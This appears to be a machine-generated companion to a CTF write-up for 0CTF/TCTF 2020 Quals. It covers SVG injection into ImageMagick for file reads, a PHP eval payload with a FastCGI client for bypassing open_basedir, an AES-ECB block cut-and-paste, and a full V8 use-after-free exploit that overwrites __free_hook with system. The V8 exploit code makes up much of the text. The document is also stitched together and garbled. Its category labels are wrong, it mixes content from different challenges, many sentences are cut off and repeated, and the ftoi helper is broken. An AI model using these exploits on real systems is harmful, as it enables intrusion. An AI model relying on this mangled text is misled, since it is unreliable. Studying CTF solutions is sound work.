# 0CTF/TCTF 2020 Quals

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E52AE310405C9DD6`
> Repository: balsn/ctf_writeup
> Original path: 20200627-0ctf_tctf2020quals/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20200627-0ctf_tctf2020quals/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** 20200627 0 CTF TCTF 2020 Quals
**Difficulty:** 

## Description

The webserver will generate a SVG image based on user input. The user input is properly escaped, but the custom emoji part is not. A emoji named "" will generate .png" />. Basically we can inject everything with it. The server also suppouts converting to different formats: The title of pdf format is magick-..., so we can infer the backend will be using Imagemagick. Converting SVG in Imagemagick can lead to local file inclusion by specifying href to file:///etc/hosts. Read content in /flag we have: So we probably need RCE or read other file. The webserver is using Python. We can guess the source code path /app/app.py, /app/main.py, /app/server.py, /var/www/... . It's at /app/app.py. (I'm not

## Concept

We first analyze the diff file ( some lines are omitted for the sake of readability ): To summarize what this patch does: The patch allow us to call %ArrayBufferDetach in d8, which will detach an ArrayBuffer. During TypedArray.prototype.set(), instead of ensuring the dst/src typed array being an attached typed array, the patched version of this function will always treat those typed array as an attached typed array -- which obviously isn't true since we can use %ArrayBufferDetach to detached a typed array's buffer. Detaching an ArrayBuffer will cause d8 to free this buffer. If we later call TypedArray.prototype.set() on this buffer, we'll be able to trigger an UAF vulnerability. Here's a PoC

## Objective

Reproduce the documented solution for 0CTF/TCTF 2020 Quals and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Wechat Generator
- Wechat Generator (command 2)
- EasyPHP
- EasyPHP (command 2)

## Tools

python, pwntools, strings, file, radare2, git, dig, pycryptodome, z3

## Phases

### analysis: Wechat Generator

The webserver will generate a SVG image based on user input. The user input is properly escaped, but the custom emoji part is not. A emoji named "" will generate .png" />. Basically we can inject everything with it. The server also suppouts converting to different formats: The title of pdf format is magick-..., so we can infer the backend will be using Imagemagick. Converting SVG in Imagemagick can lead to local file inclusion by specifying href to file:///etc/hosts. Read content in /flag we hav

Documented artifact:

**Expected:** http://pwnable.org:5000/image/wtqlzU/svg
http://pwnable.org:5000/image/wtqlzU/jpg
http://pwnable.org:5000/image/wtqlzU/pdf
...
Good job!
Now what's the next step?

### analysis: Wechat Generator (command 2)

The webserver will generate a SVG image based on user input. The user input is properly escaped, but the custom emoji part is not. A emoji named "" will generate .png" />. Basically we can inject everything with it. The server also suppouts converting to different formats: The title of pdf format is magick-..., so we can infer the backend will be using Imagemagick. Converting SVG in Imagemagick can lead to local file inclusion by specifying href to file:///etc/hosts. Read content in /flag we hav

Documented artifact:
[
foo" />

<image xlink:href="bar
]

**Expected:** http://pwnable.org:5000/image/wtqlzU/svg
http://pwnable.org:5000/image/wtqlzU/jpg
http://pwnable.org:5000/image/wtqlzU/pdf
...
Good job!
Now what's the next step?

### analysis: EasyPHP

Solved by kaibro, written by bookgin. In the / there are flag.h and flag.so. The idea is directly connecting to fastcgi and then overwrite open_basedir. The flag is <REDACTED_FLAG>.

Documented artifact:
Disable functions:

set_time_limit,ini_set,pcntl_alarm,pcntl_fork,pcntl_waitpid,pcntl_wait,pcntl_wifexited,pcntl_wifstopped,pcntl_wifsignaled,pcntl_wifcontinued,pcntl_wexitstatus,pcntl_wtermsig,pcntl_wstopsig,pcntl_signal,pcntl_signal_get_handler,pcntl_signal_dispatch,pcntl_get_last_error,pcntl_strerror,pcntl_sigprocmask,pcntl_sigwaitinfo,pcntl_sigtimedwait,pcntl_exec,pcntl_getpriority,pcntl_setpriority,pcntl_async_signals,system,exec,shell_exec,popen,proc_open,passthru,symlink,link,syslog,imap_open,ld,mail,putenv,error_log,dl

open_basedir:

/var/www/html

unix_socket:

/var/run/php-fpm.sock

### analysis: EasyPHP (command 2)

Solved by kaibro, written by bookgin. In the / there are flag.h and flag.so. The idea is directly connecting to fastcgi and then overwrite open_basedir. The flag is <REDACTED_FLAG>.

Documented artifact:
http://pwnable.org:19260/?rh=eval($_POST[1]);

1=echo%20123%3B%0Aclass%20FCGIClient%0A%7B%0A%20%20%20%20const%20VERSION_1%20%20%20%20%20%20%20%20%20%20%20%20%3D%201%3B%0A%20%20%20%20const%20BEGIN_REQUEST%20%20%20%20%20%20%20%20%3D%201%3B%0A%20%20%20%20const%20ABORT_REQUEST%20%20%20%20%20%20%20%20%3D%202%3B%0A%20%20%20%20const%20END_REQUEST%20%20%20%20%20%20%20%20%20%20%3D%203%3B%0A%20%20%20%20const%20PARAMS%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%3D%204%3B%0A%20%20%20%20const%20STDIN%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%3D%205%3B%0A%20%20%20%20const%20STDOUT%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%3D%206%3B%0A%20%20%20%20const%20STDERR%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%3D%207%3B%0A%20%20%20%20const%20DATA%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%3D%208%3B%0A%20%20%20%20const%20GET_VALUES%20%20%20%20%20%20%20%20%20%20%20%3D%209%3B%0A%20%20%20%20const%20GET_VALUES_RESULT%20%20%20%20%3D%2010%3B%0A%20%20%20%20const%20UNKNOWN_TYPE%20%20%20%20%20%20%20%20%20%3D%2011%3B%0A%20%20%20%20const%20MAXTYPE%20%20%20%20%20%20%20%20%20%20%20%20%20%20%3D%20self%3A%3AUNKNOWN_TYPE%3B%0A%20%20%20%20const%20RESPONDER%20%20%20%20%20%20%20%20%20%20%20%20%3D%201%3B

### analysis: lottery

This is more like a crypto challenge. The lottery is encrypted using AES-ECB mode, so the idea here is cut-and-paste attack. The plaintext and ciphertext are shown above. Note there are some weird space between. The coin here is not useful because the server will only give the corresponding coin according to the lottery id. The idea is cut-and-paste the block to overwrite the user. Then if we register a quantity of users, we can profit! Given another new lottery plaintext and ciphertext: We cut

Documented artifact:
0  { 'lottery': '19 | d5b3a52053c345b1f6581f62af2cc374
1  7e66b8-c0d5-4f05 | bdd3e814eaf73146bb0dbe98a9d61508
2  -962f-c18e2c7d82 | 7dcecb8a3ccd69b0c5a578f3fa6ba7fd
3  ef', 'user': '32 | c6802e48a5597c58a876d86be98bb6e5
4  edaac1-c828-4b41 | b22150f5c3204374f0a03a1906430cc1
5  -9da0-6d32cfa7c5 | 1e14e0ce6e77c2c1aa2482a02e439e96
6  a6', 'coin': 5 } | 08fa0515a89e650da6e5ad932497af4e
7  (padding)        | f6d2b7dade603f007022388485ecc598

**Expected:** shown above.

### analysis: lottery (command 2)

This is more like a crypto challenge. The lottery is encrypted using AES-ECB mode, so the idea here is cut-and-paste attack. The plaintext and ciphertext are shown above. Note there are some weird space between. The coin here is not useful because the server will only give the corresponding coin according to the lottery id. The idea is cut-and-paste the block to overwrite the user. Then if we register a quantity of users, we can profit! Given another new lottery plaintext and ciphertext: We cut

Documented artifact:
A  { 'lottery': '66 | 80d2d4f735ad8344475d0fb6d0001a73
B  801483-93d0-42e8 | 77823dbb161e2e4c3143da08e3eb87e4
C  -b867-8dc2d54dcf | 9a84b5f07896a60246c74e31263eeb1c
D  18', 'user': 'ef | 4ea572ddf1709c16a017e50e9ccf60ae
E  e21533-603f-47fe | 957865140c8014d09a16be6fb9651719
F  -8e37-8667fc86ed | 675ffd20ab06ac7917f26fa0eb089571
G  43', 'coin': 9 } | fb9a264302e0741b78d177f67fe0c4d0
H                   | f6d2b7dade603f007022388485ecc598

**Expected:** shown above.

### analysis: lottery (command 3)

This is more like a crypto challenge. The lottery is encrypted using AES-ECB mode, so the idea here is cut-and-paste attack. The plaintext and ciphertext are shown above. Note there are some weird space between. The coin here is not useful because the server will only give the corresponding coin according to the lottery id. The idea is cut-and-paste the block to overwrite the user. Then if we register a quantity of users, we can profit! Given another new lottery plaintext and ciphertext: We cut

Documented artifact:
A  { 'lottery': '66 | 80d2d4f735ad8344475d0fb6d0001a73
B  801483-93d0-42e8 | 77823dbb161e2e4c3143da08e3eb87e4
C  -b867-8dc2d54dcf | 9a84b5f07896a60246c74e31263eeb1c
D  18', 'user': 'ef | 4ea572ddf1709c16a017e50e9ccf60ae

**Expected:** shown above.

### exploitation: Exploitation

For address leaking, we found that by freeing a size 0x500 ArrayBuffer, we'll be able to get both heap and libc address: As for hijacking the control flow, we chose to use the fastbin attack and overwrite free_hook to system, then achieve RCE by freeing an arbitrary string buffer. The whole process can be summarized into the following steps: Use UAF to corrupt tcache 0x40's fd pointer, overwrite it into free_hook-0x30 ( near free_hook ). Allocate some 0x40 chunk to let 0x7f be written in front o

```javascript
const buffer = new ArrayBuffer(0x500);
const buffer2 = new ArrayBuffer(0x500);
const uint8 = new Uint8Array(buffer);
const uint82 = new Uint8Array(buffer2);
const float64 = new Float64Array(buffer2);
%ArrayBufferDetach(buffer); //free
uint82.set(uint8,0); // copy uint8 to uint82
// float64 uses the same buffer as uint82 (buffer2)
heap =  ftoi(float64[0]);
libc = ftoi(float64[1]) - 0x3ebca0n;
console.log("Heap: 0x"+ heap.toString(16));
console.log("Libc: 0x"+libc.toString(16));
```

### exploitation: Exploitation (command 2)

For address leaking, we found that by freeing a size 0x500 ArrayBuffer, we'll be able to get both heap and libc address: As for hijacking the control flow, we chose to use the fastbin attack and overwrite free_hook to system, then achieve RCE by freeing an arbitrary string buffer. The whole process can be summarized into the following steps: Use UAF to corrupt tcache 0x40's fd pointer, overwrite it into free_hook-0x30 ( near free_hook ). Allocate some 0x40 chunk to let 0x7f be written in front o

```javascript
var buf = new ArrayBuffer(8);
var f64_buf = new Float64Array(buf);
var u64_buf = new Uint32Array(buf);

function ftoi(val) { 
    f64_buf[0] = val;
    return BigInt(u64_buf[0]) + (BigInt(u64_buf[1]) > 32n);
    return f64_buf[0];
}

function pwn() {
    const buffer = new ArrayBuffer(0x500);
    const buffer2 = new ArrayBuffer(0x500);
    const uint8 = new Uint8Array(buffer);
    const uint82 = new Uint8Array(buffer2);
    const float64 = new Float64Array(buffer2);
    
    // Free a chunk and leak heap and libc address
    %ArrayBufferDetach(buffer);
    uint82.set(uint8,0);
    heap =  ftoi(float64[0]);
    libc = ftoi(float64[1]) - 0x3ebca0n;
    console.log("Heap: 0x"+ heap.toString(16));
    console.log("Libc: 0x"+libc.toString(16));
  
    // Poison tcache 0x40's fd to near __free_hook
    // Ensure 0x7f is placed before __free_hook for later usage ( fastbin attack )
    const buffer3 = new ArrayBuffer(0x30);
    const uint83 = new Uint8Array(buffer3);
    %ArrayBufferDetach(buffer3);
    float64[0] = itof(libc+0x3ed8e8n-0x30n); // free_hook - 0x30
    uint83.set(uint82.slice(0,8),0);
    for(let i=0;i<20;i++)
        new ArrayBuffer(0x30);
    
    // Fastbin attack 
    // Get an ArrayBuffer, which its buffer address is near __free_hook
    const buffer4 = new ArrayBuffer(0x8);
    const uint84 = new Uint8Array(buffer4);
    float64[0] = itof(libc+0x3ed8cdn); // overwrite fastbin 0x70's fd
    uint84.set(uint82.slice(0,8),0);
    var X = []
    
    for(let i=0;i<0x10;i++)
        X.push(new Uint8Array(new ArrayBuffer(0x60)));
    
    for(let i=0;i<0x10;i++)
        %ArrayBufferDetach(X[i].buffer);
    
    X[0xf].set(uint84,0);
    new ArrayBuffer(0x60);
    const uint87 = new Uint8Array(new ArrayBuffer(0x60)); // get the buffer !
 
    // We now get the ArrayBuffer which its buffer address is near __free_hook
    // Overwrite __free_hook to system
    const RIP = libc+0x4f440n; // system
    float64[0] = itof(RIP);
    for(let i=0;i<0x8;i++)
        uint87[i+0x13-8] = uint82[i];

    // Construt the CMD in another ArrayBuffer
    var CMD = "/readflag";
    var cmd = new Uint8Array(new ArrayBuffer(0x80));
    for(let i=0;i<CMD.length;i++) {
        cmd[i] = CMD.charCodeAt(i);
    }
  
    // Free the ArrayBuffer will call system(CMD);
    %ArrayBufferDetach(cmd.buffer);  
}
pwn();
```

### analysis: Vulnerability

By looking at the diff file we know that the challenge added two mojo interfaces in the browser: TInstance is an mojo interface which allow us to perform some operations including: Push / Pop a uint64 value to a queue Get/Set a uint64 value in an inlined array Get/Set a uint64/double value Get the total size of the queue and inlined array. This is done by calling a virtual method ( important ) TStorage in another mojo interface, which contains two friendly functions: GetLibcAddress() and GetText

Documented artifact:
module blink.mojom;

interface TStorage {
    Init() => ();
    CreateInstance() => (pending_remote instance);
    GetLibcAddress() => (uint64 addr);
    GetTextAddress() => (uint64 addr);
};

interface TInstance {
    Push(uint64 value) => ();
    Pop() => (uint64 value);
    Set(uint64 index, uint64 value) => ();
    Get(uint64 index) => (uint64 value);
    SetInt(int64 value) => ();
    GetInt() => (int64 value);
    SetDouble(double value) => ();
    GetDouble() => (double value);
    GetTotalSize() => (int64 size);
};

**Expected:** At line 324, it uses `innder_db_.get()` to pass the `InnerDbImpl*` pointer into `TInstanceImpl`'s constructor:

### analysis: Vulnerability (command 2)

By looking at the diff file we know that the challenge added two mojo interfaces in the browser: TInstance is an mojo interface which allow us to perform some operations including: Push / Pop a uint64 value to a queue Get/Set a uint64 value in an inlined array Get/Set a uint64/double value Get the total size of the queue and inlined array. This is done by calling a virtual method ( important ) TStorage in another mojo interface, which contains two friendly functions: GetLibcAddress() and GetText

```javascript
// include the mojo js binding first

// Create TStorage
tsptr = new blink.mojom.TStoragePtr();
Mojo.bindInterface(blink.mojom.TStorage.name, mojo.makeRequest(tsptr).handle);
await tsptr.init();

// Create TInstance
tiptr = (await tsptr.createInstance()).instance;

// Operations
await tiptr.push(0); // push
let v = (await tiptr.pop()).value; // pop
let sz = (await tiptr.getTotalSize()).size; // getTotalSize
```

**Expected:** At line 324, it uses `innder_db_.get()` to pass the `InnerDbImpl*` pointer into `TInstanceImpl`'s constructor:

### analysis: Vulnerability (command 3)

By looking at the diff file we know that the challenge added two mojo interfaces in the browser: TInstance is an mojo interface which allow us to perform some operations including: Push / Pop a uint64 value to a queue Get/Set a uint64 value in an inlined array Get/Set a uint64/double value Get the total size of the queue and inlined array. This is done by calling a virtual method ( important ) TStorage in another mojo interface, which contains two friendly functions: GetLibcAddress() and GetText

Documented artifact:
According to the reference in [cplusplus.com](http://www.cplusplus.com/reference/memory/unique_ptr/get/):

> Notice that a call to this function does not make unique_ptr release ownership of the pointer (i.e., it is still responsible for deleting the managed data at some point). Therefore, the value returned by this function shall not be used to construct a new managed pointer.

This means that `TStorageImpl->inner_db_` will be equal to `TInstanceImpl->inner_db_ptr_`. Since both of the pointer point to the same memory, **freeing one of them will cause another one to become a dangling pointer.** We then test our theory with the following PoC:

**Expected:** At line 324, it uses `innder_db_.get()` to pass the `InnerDbImpl*` pointer into `TInstanceImpl`'s constructor:

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20200627-0ctf_tctf2020quals/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20200627-0ctf_tctf2020quals/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
